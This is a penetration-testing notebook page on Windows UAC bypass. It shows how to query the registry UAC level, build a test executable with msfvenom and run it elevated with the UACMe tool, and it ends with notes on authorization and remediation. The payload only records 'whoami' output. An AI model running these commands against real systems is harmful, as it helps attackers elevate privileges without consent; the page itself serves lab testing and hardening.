---
description: Check the Windows UAC level and validate UAC bypass behavior in an authorized lab.
icon: user-shield
tags:
  - uac-bypass
  - windows-privilege-escalation
  - uacme
layout:
  tags:
    visible: false
---

# UAC Bypass

User Account Control limits automatic elevation for administrative actions. A UAC bypass is useful only when the current user already has a filtered administrator token or the host has a weak elevation configuration.

## Check the UAC Level

```powershell
(Get-ItemProperty -Path "HKLM:/SOFTWARE/Microsoft/Windows/CurrentVersion/Policies/System").ConsentPromptBehaviorAdmin
```

Common values:

| Value | Meaning |
| ----- | ------- |
| `0` | No UAC prompt |
| `1` | Silent elevation depending on context |
| `2` | Standard prompt |
| `5` | Stricter prompt behavior |

<figure><img src="../../.gitbook/assets/image (609).png" alt="UAC registry policy query"><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/image (610).png" alt="UAC policy value result" width="563"><figcaption></figcaption></figure>

## Prepare a Lab Validation Binary

```bash
msfvenom -p windows/exec CMD='cmd /c whoami /all > C:\Windows\Temp\uac-check.txt' -f exe -o uac-check.exe
```

## Execute with UACMe

{% embed url="https://github.com/hfiref0x/UACME" %}

```powershell
.\Akagi64.exe 23 C:\Temp\uac-check.exe
Get-Content C:\Windows\Temp\uac-check.txt
```

<figure><img src="../../.gitbook/assets/image (611).png" alt="UACMe execution in a Windows lab"><figcaption></figcaption></figure>

## Key Points

* A UAC bypass is not a true escalation from a standard user.
* Confirm the UAC level and token context before testing.
* Use a harmless validation action first, then switch to the scoped assessment action only when authorized.
* Remediate with strict UAC settings and by avoiding exposed administrator sessions.
